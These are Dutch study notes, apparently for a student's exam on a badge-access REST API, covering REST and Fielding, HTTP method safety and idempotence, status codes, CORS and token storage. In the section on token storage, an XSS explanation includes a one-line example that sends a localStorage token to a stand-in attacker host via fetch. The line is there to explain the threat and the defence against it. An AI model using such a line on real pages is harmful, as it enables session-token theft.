# Antwoorden op de open vragen

> ✏️ **Arda: dit zijn researchnotities, geen antwoorden.** Het examen vraagt per vraag 150 à 250 woorden **in je eigen woorden**, met minstens één echte bron (een link, geen chatgesprek). Schrijf onder elke vraag je antwoord en verwijder daarna de notities. Controleer de bronnen zelf: open de links en lees het stuk.

---

## Vraag 1: waar komt REST vandaan?

_(Jouw antwoord, 150 à 250 woorden.)_

**Notities**

- Let op: de vraag zegt "jouw reparatiecafé-API". Dat is waarschijnlijk een kopieerfout, want dit examen gaat over badges. Zeg in één zin dat je het op je badge-API toepast.
- De term komt van **Roy Fielding**, in zijn doctoraatsthesis *Architectural Styles and the Design of Network-based Software Architectures* (University of California, Irvine, **2000**). REST staat in hoofdstuk 5.
- Drie constraints die je in jouw code terugziet:
  - **Client-server:** de Angular-app (`badge-app`) en de API (`badge-api`) zijn 2 aparte projecten. Ook de scanners zijn gewoon een andere client van dezelfde API.
  - **Stateless:** elke request draagt zelf alles mee om ingelogd te zijn (de JWT in de cookie, of de `X-Scanner-Key`). De server bewaart geen sessie in het geheugen. Zie `authenticate()` in `src/auth.js`.
  - **Uniform interface:** resources met een eigen URL (`/badge-owners/7`) en standaardmethodes (`GET` lezen, `POST` aanmaken, `PUT` vervangen, `PATCH` deels wijzigen, `DELETE` verwijderen), plus vaste statuscodes en altijd JSON.
  - (Andere mogelijkheden: cacheable, layered system. De Angular-proxy is een tussenlaag waar de client niets van merkt.)
- **Mening over GraphQL:** denk na over wie je API gebruikt. De scanners stellen altijd dezelfde, eenvoudige vraag ("mag badge X hier binnen?"). Daar is REST eenvoudiger en makkelijker te beveiligen per route. Een argument voor GraphQL: het dashboard en de detailpagina doen meerdere requests (badge + ruimtes + logs), die je met GraphQL in één query zou krijgen. Kies zelf en geef je argumenten.

**Bronnen**

- Fielding, hoofdstuk 5: https://ics.uci.edu/~fielding/pubs/dissertation/rest_arch_style.htm

---

## Vraag 2: methodes en statuscodes

_(Jouw antwoord, 150 à 250 woorden.)_

**Notities**

- **Safe** (verandert niets op de server): `GET`, `HEAD`, `OPTIONS` (en `TRACE`).
- **Idempotent** (twee keer hetzelfde = hetzelfde resultaat op de server als één keer): alle safe methodes, plus `PUT` en `DELETE`. **Niet** idempotent: `POST`, en `PATCH` is het niet gegarandeerd.
- **DELETE twee keer in jouw API:** `DELETE /badge-owners/3`. De eerste keer: `204 No Content`, de badge is weg. De tweede keer: `404 Not Found`. De statuscode verschilt, maar de **toestand op de server** is na de 2de request dezelfde als na de 1ste (de badge bestaat niet). Dat is wat idempotent betekent. Probeer het zelf in `requests.http`.
- Een mooi tweede voorbeeld: `PUT /badge-owners/2/rooms` met `{ "roomIds": [1, 3] }`. Je kan het 10 keer sturen, het resultaat blijft "toegang tot ruimte 1 en 3". `POST /badge-owners` twee keer maakt 2 badges aan: niet idempotent.
- **401 tegenover 403:**
  - 401 Unauthorized = je bent niet (geldig) ingelogd. Voorbeeld: `GET /badge-owners` zonder cookie, of `POST /scan` met een verkeerde scanner-key.
  - 403 Forbidden = de server weet wie je bent, maar je rol mag dit niet. Voorbeeld: Security probeert `PATCH /badge-owners/1/status`.
  - Extra: een client die een badge van een andere company opvraagt, krijgt bij jou bewust **404**, zodat hij niet te weten komt dat die badge bestaat.
- **200, 201, 204:**
  - 200 OK: gelukt, met data. `GET /badge-owners`, of `POST /scan` (ook als de deur dicht blijft).
  - 201 Created: er is iets nieuws aangemaakt. `POST /badge-owners` geeft de nieuwe badgeowner terug (en een `Location`-header).
  - 204 No Content: gelukt, maar er is niets terug te sturen. `DELETE /badge-owners/:id` en `POST /logout`.

**Bronnen**

- RFC 9110, safe en idempotent methods: https://www.rfc-editor.org/rfc/rfc9110#section-9.2
- RFC 9110, statuscodes: https://www.rfc-editor.org/rfc/rfc9110#section-15
- MDN, HTTP-statuscodes: https://developer.mozilla.org/en-US/docs/Web/HTTP/Status

---

## Vraag 3: CORS

_(Jouw antwoord, 150 à 250 woorden.)_

**Notities**

- `localhost:4200` en `localhost:3000` zijn voor de browser 2 verschillende **origins** (scheme + host + **poort**). De browser volgt de *same-origin policy*: JavaScript mag het antwoord van een andere origin niet lezen, tenzij die server met CORS-headers (`Access-Control-Allow-Origin`) zegt dat het mag.
- **Insomnia werkt wel**, omdat CORS enkel in de browser bestaat. Insomnia, curl en REST Client zijn geen browser en controleren niets. CORS beschermt dus de **gebruiker** van de browser, niet je server.
- **Preflight:** voor een "niet-eenvoudige" request stuurt de browser eerst automatisch een `OPTIONS`-request met `Access-Control-Request-Method` en `Access-Control-Request-Headers`, om te vragen of het mag. Een `PATCH` is geen eenvoudige methode (enkel GET, HEAD en POST zijn dat), en de header `Authorization` is geen "veilige" header. Allebei zijn ze dus een reden voor een preflight. Antwoordt de server niet met de juiste headers, dan vertrekt de echte `PATCH` nooit.
- **Twee oplossingen tijdens de ontwikkeling:**
  1. Een **proxy** in Angular (`proxy.conf.json`): de browser praat enkel met 4200, `ng serve` stuurt `/api/...` door naar 3000. Zo werkt dit project.
  2. **CORS toelaten op de server** met het npm-pakket `cors`: `app.use(cors({ origin: 'http://localhost:4200', credentials: true }))`.
- **Zelfde domein later:** dan heb je geen CORS nodig. Laat bv. nginx (of Express zelf) de gebouwde Angular-app serveren en stuur `/api` door naar de API. Dat is hetzelfde idee als de proxy. Zeg welke je kiest en waarom.

**Bronnen**

- MDN, CORS (met preflight): https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS
- Angular, proxy naar een backend: https://angular.dev/tools/cli/serve#proxying-to-a-backend-server

---

## Vraag 4: waar bewaar je het token?

_(Jouw antwoord, 150 à 250 woorden.)_

**Notities**

- **OWASP** (HTML5 Security Cheat Sheet, deel Local Storage) raadt af om session identifiers in `localStorage` te bewaren, omdat die data altijd leesbaar is voor JavaScript. Een cookie met de vlag `httpOnly` vermijdt dat.
- **De aanval: XSS** (cross-site scripting). Kan een aanvaller ergens JavaScript in je pagina krijgen (bv. via een veld dat zonder escaping getoond wordt, of via een gehackte npm-library), dan leest die code `localStorage.getItem('token')` en stuurt het token naar zijn eigen server (bv. met `fetch('https://aanvaller.be?t=' + token)`). Met dat token doet hij zich voor als jou, tot het verloopt.
- **Het alternatief: een httpOnly cookie.** De server zet het token met `Set-Cookie` en de vlag `httpOnly`. JavaScript kan het niet lezen, en de browser stuurt het vanzelf mee. In dit project: `res.cookie('token', ..., { httpOnly: true, sameSite: 'strict' })` in `src/auth.js`.
- **Het nieuwe risico: CSRF** (cross-site request forgery). Omdat de browser de cookie automatisch meestuurt, kan een andere website proberen een request naar je API te laten vertrekken met jouw cookie. Afdekken met `SameSite=Strict` of `Lax` (zo doet dit project het), een CSRF-token, en nooit iets wijzigen met een `GET`. En natuurlijk `secure: true` (enkel via HTTPS) in productie.
- Let op: een httpOnly cookie maakt XSS niet onschuldig. De aanvaller kan dan nog altijd requests doen vanuit je pagina, hij kan alleen het token niet meenemen.

**Bronnen**

- OWASP HTML5 Security Cheat Sheet, Local Storage: https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html#local-storage
- OWASP Cross-Site Request Forgery Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html
- MDN, Set-Cookie (HttpOnly, SameSite): https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie
